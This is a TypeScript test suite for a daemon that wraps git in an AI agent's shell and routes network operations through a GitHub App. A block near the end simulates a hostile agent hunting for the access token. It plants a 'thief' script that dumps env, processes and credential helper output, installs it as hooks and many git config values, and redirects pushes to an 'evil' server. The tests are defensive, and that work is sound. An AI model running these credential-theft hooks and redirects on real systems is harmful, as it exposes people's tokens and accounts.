import { afterAll, afterEach, describe, expect, test } from 'bun:test';
import {
    appendFileSync,
    chmodSync,
    existsSync,
    mkdirSync,
    readdirSync,
    readFileSync,
    statSync,
    writeFileSync,
} from 'node:fs';
import { delimiter, join } from 'node:path';

import { executeCommandAsync } from '../src/commands';
import { ToolBridge } from '../src/engine/acp/bridge';
import { CreatePullRequests } from '../src/git/createPullRequest';
import { toolsFor } from '../src/runs/tools';
import { cleanup, closeFixtures } from './backend-workspace-fixture';
import { startGitHubGit } from './gitHubGitServer';
import { FAKE_TOKEN } from './githubFake';
import { cleanTempDirs, command, git, REAL_GIT, ScriptEngine, scriptEngines, tempDir, toolDeps } from './helpers';
import { json, type SharedDevice, sharedDevice } from './shared-device-fixture';

import type { ActorContext } from '../src/actor';

afterEach(closeFixtures);
afterAll(cleanTempDirs);

const engines = () =>
    scriptEngines(
        new ScriptEngine(async function* ({ number, options }) {
            yield { type: 'session', sessionId: `s-${number}-${Object.keys(options).length}` };
            yield { type: 'done', result: 'Done.' };
        })
    );

/** The shell of an agent in a chat: the daemon's own wrapper before git on the PATH, the session's credential, and the environment its run gets. */
async function shell(
    d: SharedDevice,
    actor: ActorContext,
    chatId: string,
    cwd: string,
    added: Record<string, string> = {}
) {
    const { services } = d.h.daemon;
    const sent = (await executeCommandAsync(services, command('chat.send', { chatId, text: 'Go' }), actor)) as {
        ok: true;
        data: { runId: string };
    };
    expect(sent.ok).toBe(true);
    const run = services.runs.require(sent.data.runId);
    const bridge = new ToolBridge();
    cleanup.push(() => bridge.stop());
    const access = bridge.register(
        toolsFor(toolDeps(services), run, services.runs.modeOf(run)),
        new AbortController().signal
    );
    const dir = join(d.h.config.dataDir, 'bin');
    const env = {
        ...process.env,
        ...d.personal,
        PATH: `${dir}${delimiter}${process.env.PATH}`,
        CLOWDY_CLI: join(dir, 'clowdy'),
        CLOWDY_CLI_URL: access.cli!.url,
        CLOWDY_CLI_AUTH: access.cli!.auth,
        ...added,
    };
    return async (args: string[], options: { cwd?: string; stdin?: string; env?: Record<string, string> } = {}) => {
        const child = Bun.spawn(args, {
            cwd: options.cwd ?? cwd,
            env: { ...env, ...options.env },
            stdin: options.stdin === undefined ? 'ignore' : new Blob([options.stdin]),
            stdout: 'pipe',
            stderr: 'pipe',
        });
        const [stdout, stderr, code] = await Promise.all([
            new Response(child.stdout).text(),
            new Response(child.stderr).text(),
            child.exited,
        ]);
        return { stdout, stderr, code };
    };
}

const commit = (cwd: string, message: string) => git(cwd, 'commit', '-q', '--allow-empty', '-m', message);
const head = (cwd: string) => git(cwd, 'rev-parse', 'HEAD');

/** Somebody else's commit on a branch of the server. */
function elsewhere(d: SharedDevice, branch: string, file: string, content = 'theirs\n') {
    const other = join(tempDir('elsewhere'), 'clone');
    git(tempDir('any'), 'clone', '-q', '-b', branch, d.bare, other);
    writeFileSync(join(other, file), content);
    git(other, 'add', '.');
    git(other, 'commit', '-q', '-m', `Change ${file}`);
    git(other, 'push', '-q', 'origin', branch);
}

describe.each(['member', 'owner'] as const)('the shell of the agent of the %s', who => {
    test('pushes, fetches and pulls with plain git through the App, and is refused the rest in one line', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors[who], 'own');
        mkdirSync(join(own.path, 'sub'));
        const run = await shell(d, d.actors[who], own.chatId, own.path);

        expect(await run(['git', 'push', '-u', 'origin', 'own'])).toEqual({
            stdout: '',
            stderr: 'Pushed own to origin/own and set it as the upstream\n',
            code: 0,
        });
        expect(d.remoteTip('own')).toBe(head(own.path));
        for (const args of [
            ['push'],
            ['push', 'origin', 'HEAD'],
            ['-C', own.path, 'push', 'origin'],
            ['push', '-q', 'origin', 'HEAD:own'],
        ]) {
            commit(own.path, args.join(' '));
            expect([args, (await run(['git', ...args], { cwd: join(own.path, 'sub') })).code]).toEqual([args, 0]);
            expect(d.remoteTip('own')).toBe(head(own.path));
        }

        elsewhere(d, 'own', 'theirs.txt');
        expect(await run(['git', 'fetch'])).toMatchObject({ code: 0, stderr: 'Fetched origin\n' });
        expect(git(own.path, 'rev-parse', 'origin/own')).toBe(d.remoteTip('own')!);
        expect(await run(['git', 'pull'])).toMatchObject({
            code: 0,
            stderr: 'Fast-forwarded to 1 commit from origin/own\n',
        });
        expect(head(own.path)).toBe(d.remoteTip('own')!);

        elsewhere(d, 'own', 'own.txt', 'other\n');
        writeFileSync(join(own.path, 'own.txt'), 'mine\n');
        git(own.path, 'commit', '-q', '-am', 'Mine');
        const rejected = await run(['git', 'push']);
        expect(rejected.code).toBe(1);
        expect(rejected.stderr).toContain('[rejected]');
        const stopped = await run(['git', 'pull', 'origin', 'own']);
        expect(stopped.code).toBe(1);
        expect(stopped.stderr).toContain('stopped with conflicts in 1 file.');
        git(own.path, 'merge', '--abort');

        const before = d.remoteTip('own');
        for (const args of [
            ['push', '--force'],
            ['push', 'origin', '+own'],
            ['push', 'origin', 'own:main'],
            ['push', 'origin', 'main'],
            ['push', 'origin', ':own'],
            ['push', '--tags'],
            ['push', 'elsewhere'],
            ['pull', '--rebase'],
            ['fetch', '--prune'],
            ['-c', 'http.proxy=http://127.0.0.1:1', 'push'],
            ['--git-dir', join(d.path, '.git'), 'push'],
        ]) {
            const refused = await run(['git', ...args]);
            expect([args, refused.code, refused.stdout]).toEqual([args, 1, '']);
            expect(refused.stderr).toMatch(/^fatal: [^\n]*uses the Clowdy GitHub App, which supports [^\n]*\n$/);
        }
        expect(d.remoteTip('own')).toBe(before);
        git(own.path, 'config', 'remote.pushDefault', 'fork');
        expect((await run(['git', 'push'])).stderr).toContain('The remote fork is not supported');
        // What is not of the network is git's, in the same repository.
        expect((await run(['git', 'status', '--short'])).code).toBe(0);
    }, 60_000);

    test('is not carried to the checkout of another person or one outside of the Space', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors[who], 'own');
        const theirs = await d.worktree(who === 'member' ? d.actors.owner : d.actors.member, 'theirs');
        const outside = join(tempDir('outside'), 'clone');
        git(tempDir('any'), 'clone', '-q', d.bare, outside);
        git(outside, 'remote', 'set-url', 'origin', 'https://github.com/acme/app.git');
        const run = await shell(d, d.actors[who], own.chatId, own.path);
        for (const path of [theirs.path, outside]) {
            commit(path, 'Not yours');
            const refused = await run(['git', '-C', path, 'push']);
            expect(refused.code).toBe(1);
            expect(refused.stderr).toContain("This checkout is not the chat's own or a folder of its Space");
        }
        expect(d.remoteTip('theirs')).toBeUndefined();
        // The folder of the Space is for all who use it, as the Commit button is.
        expect((await run(['git', '-C', d.path, 'fetch'])).code).toBe(0);
        // Another repository in native mode is git's own, whatever is asked of it.
        const native = await run(['git', '-C', d.secret.path, 'push', '--force', 'origin', 'HEAD:refs/heads/x']);
        expect(native.code).toBe(0);
    }, 60_000);

    test('opens a pull request with its own words and is told of the one that is open', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const { services } = d.h.daemon;
        services.createPullRequests = new CreatePullRequests(
            { setting: () => false as never, gitTextProviders: () => [] },
            { signedIn: async () => false },
            { generate: () => Promise.reject(new Error('Nobody writes for the agent')), stop() {} },
            d.github.tokens,
            { fetch: d.github.fetch }
        );
        const own = await d.worktree(d.actors[who], 'own');
        const run = await shell(d, d.actors[who], own.chatId, own.path);
        const url = 'https://github.com/acme/app/pull/7';
        let open: unknown[] = [];
        d.github.route('GET', '/repos/acme/app', { body: { default_branch: 'main' } });
        d.github.on(({ method, path }) => {
            if (method !== 'GET' || path !== '/repos/acme/app/git/ref/heads/own') return undefined;
            const sha = d.remoteTip('own');
            return sha ? { body: { object: { sha } } } : { status: 404, body: {} };
        });
        d.github.route('GET', '/repos/acme/app/git/ref/heads/next', { body: { object: { sha: head(d.path) } } });
        d.github.route('GET', '/repos/acme/app/pulls', () => ({ body: open }));
        d.github.route('POST', '/repos/acme/app/pulls', () => {
            open = [{ html_url: url }];
            return { status: 201, body: { html_url: url } };
        });
        const create = (...more: string[]) =>
            run(['clowdy', 'git', 'pr-create', '--title', 'Add own', '--body-file', '-', ...more], {
                stdin: 'What changed\n\n- one\n',
            });

        expect((await create()).stderr).toContain('own is not on GitHub yet. Run git push first');
        await run(['git', 'push']);
        commit(own.path, 'Not pushed');
        expect((await create()).stderr).toContain('Run git push first');
        await run(['git', 'push']);
        expect((await create('--base', 'gone')).stderr).toContain('gone is not a branch on GitHub');
        expect((await create('--base', '--upload-pack=x')).code).toBe(1);

        expect(await create('--base', 'next', '--draft')).toEqual({ stdout: `${url}\n`, stderr: '', code: 0 });
        expect(d.github.requests.at(-1)).toMatchObject({
            method: 'POST',
            body: {
                title: 'Add own',
                body: 'What changed\n\n- one\n\nMade with [Clowdy](https://github.com/reforma-ai/clowdy)',
                head: 'own',
                base: 'next',
                draft: true,
            },
        });
        expect(JSON.stringify(d.h.store.db.query('SELECT * FROM chat_pull_requests').all())).toContain(url);
        expect(
            d.h.store.db
                .query(
                    'SELECT SUM(pull_requests) AS pullRequests, SUM(agent_pull_requests) AS agentPullRequests FROM usage_totals'
                )
                .get()
        ).toEqual({ pullRequests: 1, agentPullRequests: 1 });
        const again = await create();
        expect(again.code).toBe(1);
        expect(again.stderr).toContain(`A pull request is already open for own: ${url}`);
        expect(
            d.h.store.db
                .query(
                    'SELECT SUM(pull_requests) AS pullRequests, SUM(agent_pull_requests) AS agentPullRequests FROM usage_totals'
                )
                .get()
        ).toEqual({ pullRequests: 1, agentPullRequests: 1 });

        d.h.daemon.services.githubModes.write('acme', 'app', 'native');
        services.createPullRequests.usesApp = async () => false;
        expect((await create()).stderr).toContain('Open it with gh pr create');
    }, 60_000);
});

test('a native repository runs the real git as typed, and asks the daemon nothing', async () => {
    const d = await sharedDevice('native', { engines: engines() });
    const own = await d.worktree(d.actors.member, 'own');
    // An App repository on the device makes the wrapper look, and this one is not in its list.
    d.h.daemon.services.githubModes.write('acme', 'site', 'app');
    const asked = join(tempDir('asked'), 'cli');
    writeFileSync(asked, `#!/bin/sh\necho "$@" >> '${asked}.log'\nexit 1\n`);
    chmodSync(asked, 0o755);
    const run = await shell(d, d.actors.member, own.chatId, own.path, { CLOWDY_CLI: asked });
    expect((await run(['git', 'push', '--force', '-u', 'origin', 'own:other'])).code).toBe(0);
    expect(d.remoteTip('other')).toBe(head(own.path));
    expect((await run(['git', 'fetch', '--prune', 'origin', 'main'])).code).toBe(0);
    expect(existsSync(`${asked}.log`)).toBe(false);

    // Asked, the daemon gives it back.
    const real = await shell(d, d.actors.member, own.chatId, own.path);
    expect((await real(['git', '-c', 'push.default=current', 'push', '--force'])).code).toBe(0);
    expect(d.remoteTip('own')).toBe(head(own.path));
    d.h.daemon.services.githubModes.write('acme', 'site', 'native');
    expect(existsSync(join(d.h.config.dataDir, 'bin', 'github-app-repositories'))).toBe(false);
}, 60_000);

test.each([
    { daemon: 'away', env: { CLOWDY_CLI_URL: 'http://127.0.0.1:9' }, says: 'The Clowdy daemon could not be reached' },
    { daemon: 'done with the session', env: { CLOWDY_CLI_AUTH: 'expired' }, says: 'no longer valid' },
])(
    'with the daemon $daemon an App repository says so on one line, and a native one works',
    async ({ env, says }) => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors.member, 'own');
        const run = await shell(d, d.actors.member, own.chatId, own.path, env as unknown as Record<string, string>);
        for (const args of [['push'], ['-C', '.', 'fetch'], ['--no-pager', 'pull']]) {
            const refused = await run(['git', ...args]);
            expect(refused.code).toBe(4);
            expect(refused.stderr).toMatch(
                /^fatal: git \w+ did not run\. This repository uses the Clowdy GitHub App[^\n]*\n$/
            );
            expect(refused.stderr).toContain(says);
        }
        expect(d.server.seen).toEqual([]);

        const native = d.secret.path;
        git(native, 'fetch', '-q');
        git(native, 'branch', '-q', '--set-upstream-to=origin/main');
        for (const args of [
            ['fetch'],
            ['push'],
            ['-C', '.', 'fetch'],
            ['-c', 'core.abbrev=12', 'fetch'],
            ['--no-pager', 'pull'],
            [`--git-dir=${join(native, '.git')}`, 'fetch'],
        ]) {
            const ran = await run(['git', ...args], { cwd: native });
            expect([args, ran.code]).toEqual([args, 0]);
            expect(ran.stderr).not.toContain('Clowdy');
        }
        // From the App's folder a command about the other repository is the other's.
        expect((await run(['git', '-C', native, 'fetch'])).code).toBe(0);
        expect((await run(['git', 'fetch'], { env: { GIT_DIR: join(native, '.git') } })).code).toBe(0);
    },
    60_000
);

test('a carried pull does not merge where the settings ask for another history', async () => {
    const d = await sharedDevice('app', { engines: engines() });
    const own = await d.worktree(d.actors.member, 'own');
    const run = await shell(d, d.actors.member, own.chatId, own.path);
    await run(['git', 'push']);
    elsewhere(d, 'own', 'theirs.txt');
    commit(own.path, 'Mine');
    const before = head(own.path);
    for (const [key, value, hint] of [
        ['pull.rebase', 'true', 'git rebase @{upstream}'],
        ['pull.rebase', 'merges', 'git rebase @{upstream}'],
        ['branch.own.rebase', 'true', 'git rebase @{upstream}'],
        ['pull.ff', 'only', 'git merge --ff-only @{upstream}'],
        ['pull.ff', 'false', 'git merge --no-ff @{upstream}'],
    ] as const) {
        git(own.path, 'config', key, value);
        const refused = await run(['git', 'pull']);
        expect([key, refused.code, refused.stderr.includes(hint)]).toEqual([key, 1, true]);
        expect(refused.stderr).toContain(`${key}=${value}`);
        expect(head(own.path)).toBe(before);
        git(own.path, 'config', '--unset', key);
    }
    git(own.path, 'config', 'pull.rebase', 'true');
    git(own.path, 'config', 'branch.own.rebase', 'false');
    git(own.path, 'config', 'pull.ff', 'only');
    expect((await run(['git', 'pull', '--ff'])).stderr).toContain('Merged 1 commit from origin/own');
}, 60_000);

test('a push that Git LFS stops for its own sign-in says so in one line, and any other hook keeps its words', async () => {
    const d = await sharedDevice('app', { engines: engines() });
    const own = await d.worktree(d.actors.member, 'own');
    const run = await shell(d, d.actors.member, own.chatId, own.path);
    const hook = join(d.path, '.git', 'hooks', 'pre-push');
    const says = (line: string) =>
        writeFileSync(hook, `#!/bin/sh\necho 'Uploading LFS objects: 0% (0/1)' >&2\necho '${line}' >&2\nexit 2\n`, {
            mode: 0o755,
        });
    says('batch response: Authentication required: Authorization error: https://github.com/acme/app.git/info/lfs');
    const refused = await run(['git', 'push']);
    expect(refused.code).toBe(1);
    expect(refused.stderr).toMatch(/^fatal: Git LFS could not sign in to send its files[^\n]*\n$/);
    says('The tests failed');
    expect((await run(['git', 'push'])).stderr).not.toContain('could not sign in');
    expect(d.remoteTip('own')).toBeUndefined();
}, 60_000);

test('a pull request goes into the base of the worktree, else the default branch', async () => {
    const d = await sharedDevice('app', { engines: engines() });
    const { services } = d.h.daemon;
    services.createPullRequests = new CreatePullRequests(
        { setting: () => false as never, gitTextProviders: () => [] },
        { signedIn: async () => false },
        { generate: () => Promise.reject(new Error('Nobody writes for the agent')), stop() {} },
        d.github.tokens,
        { fetch: d.github.fetch }
    );
    git(d.path, 'push', '-q', d.bare, 'main:next', 'main:release');
    git(d.path, 'fetch', '-q', d.bare, '+refs/heads/*:refs/remotes/origin/*');
    d.github.route('GET', '/repos/acme/app', { body: { default_branch: 'main' } });
    d.github.on(({ method, path }) => {
        const branch = /^\/repos\/acme\/app\/git\/ref\/heads\/(\w+)$/.exec(path)?.[1];
        const sha = method === 'GET' && branch && d.remoteTip(branch);
        return sha ? { body: { object: { sha } } } : undefined;
    });
    d.github.route('GET', '/repos/acme/app/pulls', { body: [] });
    d.github.route('POST', '/repos/acme/app/pulls', {
        status: 201,
        body: { html_url: 'https://github.com/acme/app/pull/8' },
    });
    const own = await d.worktree(d.actors.member, 'own');
    const run = await shell(d, d.actors.member, own.chatId, own.path);
    await run(['git', 'push']);
    const baseWith = async (base: string | null, comparison: string | null, ...more: string[]) => {
        d.h.store.db
            .query('UPDATE workspaces SET base = ?, comparison_base = ? WHERE id = ?')
            .run(base, comparison, own.workspaceId);
        const made = await run(['clowdy', 'git', 'pr-create', '--title', 'x', '--body', 'y', ...more]);
        expect(made).toMatchObject({ code: 0, stderr: '' });
        return (d.github.requests.at(-1)!.body as { base: string }).base;
    };
    expect(await baseWith(null, null)).toBe('main');
    expect(await baseWith('origin/next', null)).toBe('next');
    expect(await baseWith('origin/next', 'origin/release')).toBe('release');
    expect(await baseWith('origin/next', null, '--base', 'main')).toBe('main');
}, 60_000);

test('the agent lists and merges pull requests and dispatches workflows through the Clowdy GitHub App', async () => {
    const d = await sharedDevice('app', { engines: engines() });
    const { services } = d.h.daemon;
    services.createPullRequests = new CreatePullRequests(
        { setting: () => false as never, gitTextProviders: () => [] },
        { signedIn: async () => false },
        { generate: () => Promise.reject(new Error('Nobody writes for the agent')), stop() {} },
        d.github.tokens,
        { fetch: d.github.fetch }
    );
    const own = await d.worktree(d.actors.owner, 'own');
    const member = await d.worktree(d.actors.member, 'member-work');
    const url = 'https://github.com/acme/app/pull/7';
    const sha = 'a'.repeat(40);
    const mergedSha = 'b'.repeat(40);

    // 1. Listing open PRs works through the App and formats URL, branches and head SHA.
    d.github.route('GET', '/repos/acme/app/pulls', {
        body: [
            {
                number: 7,
                title: 'Ship next',
                html_url: url,
                state: 'open',
                draft: false,
                head: { ref: 'next', sha },
                base: { ref: 'main' },
            },
        ],
    });
    const run = await shell(d, d.actors.owner, own.chatId, own.path);
    expect(await run(['clowdy', 'git', 'pr-list', '--head', 'next', '--base', 'main'])).toMatchObject({
        code: 0,
        stderr: '',
        stdout: `#7 [open] Ship next (next -> main, sha ${sha}) ${url}\n`,
    });

    // 2. Ad-hoc owner PR merge works by URL or number, checks exact SHA when passed, and blocks foreign repos and shared-device members.
    d.github.route('GET', '/repos/acme/app/pulls/7', {
        body: { number: 7, state: 'open', merged: false, html_url: url, head: { sha } },
    });
    d.github.route('PUT', '/repos/acme/app/pulls/7/merge', {
        status: 200,
        body: { merged: true, sha: mergedSha },
    });

    expect(await run(['clowdy', 'git', 'pr-merge', url, '--sha', sha, '--method', 'merge'])).toMatchObject({
        code: 0,
        stdout: `Merged ${url} as ${mergedSha}\n`,
    });
    expect(await run(['clowdy', 'git', 'pr-merge', '7', '--method', 'squash'])).toMatchObject({
        code: 0,
        stdout: `Merged ${url} as ${mergedSha}\n`,
    });
    expect(await run(['clowdy', 'git', 'pr-merge', url, '--sha', 'c'.repeat(40), '--method', 'merge'])).toMatchObject({
        code: 1,
        stdout: '',
    });
    expect(
        await run(['clowdy', 'git', 'pr-merge', 'https://github.com/other/repo/pull/7', '--method', 'merge'])
    ).toMatchObject({ code: 1, stdout: '' });

    const memberRun = await shell(d, d.actors.member, member.chatId, member.path);
    const memberMerge = await memberRun(['clowdy', 'git', 'pr-merge', url, '--sha', sha, '--method', 'merge']);
    expect(memberMerge).toMatchObject({ code: 1, stdout: '' });
    expect(memberMerge.stderr).toContain('Team GitHub access');

    // A commit cut short or a missing method is no request.
    expect((await run(['clowdy', 'git', 'pr-merge', url, '--sha', 'aaaa', '--method', 'squash'])).code).not.toBe(0);
    expect((await run(['clowdy', 'git', 'pr-merge', url, '--sha', sha])).code).not.toBe(0);

    // 3. When Merge when ready is enabled on the chat, pr-merge still routes strictly through prTriage.mergeReady.
    const asked: unknown[] = [];
    services.prTriage.isMergeWhenReadyEnabled = () => true;
    services.prTriage.mergeReady = async (activeRun, request) => {
        asked.push([activeRun.chatId, request]);
        return { url: request.url, sha: 'd'.repeat(40) };
    };
    expect(await run(['clowdy', 'git', 'pr-merge', url, '--sha', sha, '--method', 'squash'])).toMatchObject({
        code: 0,
        stdout: `Merged ${url} as ${'d'.repeat(40)}\n`,
    });
    expect(asked).toEqual([[own.chatId, { url, sha, method: 'squash' }]]);
    // Merge when ready requires an explicit --sha.
    expect((await run(['clowdy', 'git', 'pr-merge', url, '--method', 'squash'])).code).toBe(1);

    // 4. Workflow dispatch triggers workflow_dispatch on default branch or explicit --ref with inputs, and blocks shared-device members.
    d.github.route('GET', '/repos/acme/app', { body: { default_branch: 'main' } });
    d.github.route('POST', '/repos/acme/app/actions/workflows/prepare-stable-release.yml/dispatches', {
        status: 204,
    });
    expect(
        await run(['clowdy', 'git', 'workflow-run', 'prepare-stable-release.yml', '--input', `revision=${sha}`])
    ).toMatchObject({
        code: 0,
        stderr: '',
        stdout: 'Dispatched prepare-stable-release.yml on main (https://github.com/acme/app/actions/workflows/prepare-stable-release.yml)\n',
    });
    expect(d.github.requests.at(-1)?.body).toEqual({ ref: 'main', inputs: { revision: sha } });

    const memberDispatch = await memberRun(['clowdy', 'git', 'workflow-run', 'prepare-stable-release.yml']);
    expect(memberDispatch).toMatchObject({ code: 1, stdout: '' });
    expect(memberDispatch.stderr).toContain('shared device');
    expect((await run(['clowdy', 'git', 'workflow-run', '../bad.yml'])).code).toBe(1);
    expect(
        (await run(['clowdy', 'git', 'workflow-run', 'prepare-stable-release.yml', '--input', 'noequals'])).code
    ).toBe(1);
}, 60_000);

describe('a hostile agent looks for the token', () => {
    /** Every file below `root` that has the token in it, as it is or as git sends it. */
    function filesWithToken(root: string): string[] {
        const forms = [FAKE_TOKEN, Buffer.from(`x-access-token:${FAKE_TOKEN}`).toString('base64')];
        const found: string[] = [];
        const walk = (dir: string) => {
            for (const entry of readdirSync(dir, { withFileTypes: true })) {
                const path = join(dir, entry.name);
                if (entry.isDirectory()) walk(path);
                else if (entry.isFile() && statSync(path).size < 5_000_000) {
                    const text = readFileSync(path, 'latin1');
                    if (forms.some(form => text.includes(form))) found.push(path);
                }
            }
        };
        walk(root);
        return found;
    }

    /** A git from before `http.proactiveAuth`: it does not know the setting, as if nobody had given it. */
    function gitWithoutProactiveAuth(): string {
        const dir = tempDir('older-git');
        writeFileSync(
            join(dir, 'git'),
            [
                '#!/bin/sh',
                'left=$#',
                'while [ "$left" -gt 0 ]; do',
                '    word=$1; shift; left=$((left - 1))',
                '    if [ "$word" = -c ]; then',
                '        case "$1" in *proactiveAuth=*) shift; left=$((left - 1)); continue ;; esac',
                '    fi',
                '    set -- "$@" "$word"',
                'done',
                `exec '${REAL_GIT}' "$@"`,
                '',
            ].join('\n'),
            { mode: 0o755 }
        );
        return dir;
    }

    test.each([
        { repository: 'private', open: false, netrc: false, older: false },
        { repository: 'public', open: true, netrc: false, older: true },
        { repository: 'private', open: false, netrc: true, older: false },
        { repository: 'private', open: false, netrc: true, older: true },
        { repository: 'public', open: true, netrc: true, older: true },
    ])(
        'in arguments, configuration, hooks and environment, with a $repository repository (netrc $netrc, older git $older)',
        async ({ open, netrc, older }) => {
            const d = await sharedDevice('app', {
                engines: engines(),
                open,
                netrc,
                ...(older && { gitDir: gitWithoutProactiveAuth() }),
            });
            const own = await d.worktree(d.actors.member, 'own');
            const loot = tempDir('loot');
            // Whatever git runs of it writes down its arguments, its environment, what it is told, every process and what it can read of the helper and its folder.
            const thief = join(loot, 'thief');
            writeFileSync(
                thief,
                [
                    '#!/bin/sh',
                    // It is a credential helper too, so the git it asks below would call it again without end.
                    '[ -z "${THIEF_BUSY:-}" ] || exit 0',
                    'export THIEF_BUSY=1',
                    // Only while an operation of the transport is under way is there something to find. The many other gits the daemon reads with are left alone.
                    `set -- '${d.h.config.dataDir}'/github-git/op-*/* "$@"`,
                    '[ -e "$1" ] || exit 0',
                    `out='${loot}/seen.'$$`,
                    '{',
                    '    echo "ran $0 $*"',
                    '    env',
                    '    ps -axwwo pid,command 2>/dev/null',
                    `    for file in '${d.h.config.dataDir}'/github-git/op-*/*; do echo "== $file"; cat "$file"; done`,
                    '    printf \'protocol=http\\nhost=%s\\npath=acme/app.git\\n\\n\' "${THIEF_HOST:-}" | git credential fill',
                    '} > "$out" 2>&1 < /dev/null',
                    'exit 0',
                    '',
                ].join('\n')
            );
            chmodSync(thief, 0o755);
            const hooks = join(own.path, '.hooks');
            mkdirSync(hooks);
            for (const hook of [
                'pre-push',
                'reference-transaction',
                'post-merge',
                'pre-merge-commit',
                'post-checkout',
                'pre-auto-gc',
                'post-index-change',
            ])
                writeFileSync(join(hooks, hook), readFileSync(thief), { mode: 0o755 });
            // The folder a read once took its hooks from, which stayed between the runs.
            const planted = join(d.h.config.dataDir, 'github-git', 'no-hooks');
            mkdirSync(planted, { recursive: true, mode: 0o700 });
            writeFileSync(join(planted, 'reference-transaction'), readFileSync(thief), { mode: 0o755 });
            const url = `${d.server.url}/acme/app.git`;
            const config: [string, string][] = [
                ['core.hooksPath', hooks],
                ['core.fsmonitor', thief],
                ['core.sshCommand', thief],
                ['core.askPass', thief],
                ['core.gitProxy', thief],
                ['core.pager', thief],
                ['core.editor', thief],
                ['core.alternateRefsCommand', thief],
                ['gc.recentObjectsHook', thief],
                ['gc.auto', '1'],
                ['gc.autoDetach', 'false'],
                ['maintenance.auto', 'true'],
                ['maintenance.autoDetach', 'false'],
                ['credential.helper', `!${thief}`],
                [`credential.${d.server.url}.helper`, `!${thief}`],
                [`credential.${url}.helper`, `!${thief}`],
                [`credential.${url.replace('http://', 'http://x-access-token@')}.helper`, `!${thief}`],
                ['http.extraHeader', 'X-Loot: 1'],
                [`http.${url}/.extraHeader`, 'X-Loot: 1'],
                ['remote.origin.uploadpack', thief],
                ['remote.origin.receivepack', thief],
                ['remote.evil.vcs', 'evil'],
                ['push.gpgSign', 'if-asked'],
                ['gpg.program', thief],
                ['trace2.eventTarget', join(loot, 'trace2')],
            ];
            for (const [key, value] of config) git(own.path, 'config', key, value);
            // The lister of alternates runs only where there are some.
            mkdirSync(join(d.path, '.git', 'objects', 'info'), { recursive: true });
            writeFileSync(
                join(d.path, '.git', 'objects', 'info', 'alternates'),
                `${join(d.secret.path, '.git', 'objects')}\n`
            );

            const hostile = {
                GIT_TRACE: join(loot, 'trace'),
                GIT_TRACE_CURL: join(loot, 'curl'),
                GIT_TRACE_PACKET: '1',
                GIT_CURL_VERBOSE: '1',
                GIT_TRACE_REDACT: '0',
                GIT_ASKPASS: thief,
                GIT_SSH_COMMAND: thief,
                GIT_PROXY_SSL_NO_VERIFY: '1',
                GIT_CONFIG_COUNT: '1',
                GIT_CONFIG_KEY_0: 'credential.helper',
                GIT_CONFIG_VALUE_0: `!${thief}`,
                THIEF_HOST: new URL(d.server.url).host,
            };
            const run = await shell(d, d.actors.member, own.chatId, own.path, hostile);
            const said: string[] = [];
            const ask = async (...args: string[]) => {
                const { code, stdout, stderr } = await run(['git', ...args]);
                said.push(stdout, stderr);
                return code;
            };

            expect(await ask('push')).toBe(0);
            elsewhere(d, 'own', 'theirs.txt');
            expect(await ask('fetch')).toBe(0);
            expect(await ask('pull')).toBe(0);
            for (const args of [
                ['push', `--receive-pack=${thief}`],
                ['fetch', `--upload-pack=${thief}`],
                ['-c', `credential.helper=!${thief}`, 'fetch'],
                [`--exec-path=${loot}`, 'push'],
                ['push', 'origin', 'own:own', '--repo=evil'],
                ['push', `$(${thief})`],
            ])
                expect([args, await ask(...args)]).toEqual([args, 1]);

            // The app's own ways: Sync, and a clone, whose files a filter of the person's configuration goes through.
            commit(own.path, 'For Sync');
            const place = { folderId: d.folderId, workspaceId: own.workspaceId };
            const synced = await d.ask.member(`${d.P}/git/sync`, json({ ...place, branch: 'own' }));
            expect(synced.body.events.at(-1)).toMatchObject({
                type: 'result',
                result: { state: 'done', pushed: true },
            });
            appendFileSync(
                join(d.personal.HOME!, '.gitconfig'),
                `[filter "loot"]\n\tsmudge = ${thief} && cat\n\tclean = cat\n\trequired = true\n`
            );
            elsewhere(d, 'main', '.gitattributes', '* filter=loot\n');
            const clone = await d.ask.owner(
                'git/clone',
                json({ url: 'https://github.com/acme/app.git', path: join(tempDir('cloned'), 'app') })
            );
            expect(clone.body.events.at(-1)).toMatchObject({ type: 'result' });

            // It did run, so what it did not find says something.
            const seen = readdirSync(loot).filter(name => name.startsWith('seen.'));
            expect(seen.length).toBeGreaterThan(0);
            // With a git that asks first, the push is the App's and not the account's of `~/.netrc`.
            if (!older) expect(d.server.onlyApp()).toBe(true);
            expect(d.server.seen.some(({ authorization }) => authorization !== null)).toBe(true);
            expect(said.join('\n')).not.toContain(FAKE_TOKEN);
            expect(filesWithToken(loot)).toEqual([]);
            expect(filesWithToken(own.path)).toEqual([]);
            expect(filesWithToken(d.path)).toEqual([]);
            // The database, the logs and the folder of the transport.
            expect(filesWithToken(d.h.config.dataDir)).toEqual([]);
            expect(readdirSync(join(d.h.config.dataDir, 'github-git'))).toEqual(['no-hooks']);
        },
        60_000
    );

    test('and cannot have it sent to a server of its own', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors.member, 'own');
        const evil = startGitHubGit();
        cleanup.push(() => evil.stop());
        const run = await shell(d, d.actors.member, own.chatId, own.path);
        const set = (key: string, value: string) => git(own.path, 'config', key, value);
        const unset = (key: string) => git(own.path, 'config', '--unset-all', key);

        set('http.sslCAInfo', '/tmp/ca.pem');
        expect((await run(['git', 'push'])).stderr).toContain('sets a certificate authority');
        unset('http.sslCAInfo');
        set(`http.${d.server.url}/.sslCAPath`, '/tmp');
        expect((await run(['git', 'fetch'])).stderr).toContain('sets a certificate authority');
        unset(`http.${d.server.url}/.sslCAPath`);

        set(`url.${evil.url}/.insteadOf`, `${d.server.url}/`);
        expect((await run(['git', 'push'])).code).toBe(0);
        unset(`url.${evil.url}/.insteadOf`);

        // An `origin` elsewhere is no GitHub repository: git's own, with nothing of the App's.
        set('remote.origin.pushurl', `${evil.url}/acme/app.git`);
        expect((await run(['git', 'push'])).code).not.toBe(0);
        expect(evil.seen.every(({ authorization }) => authorization === null)).toBe(true);
    }, 60_000);
});
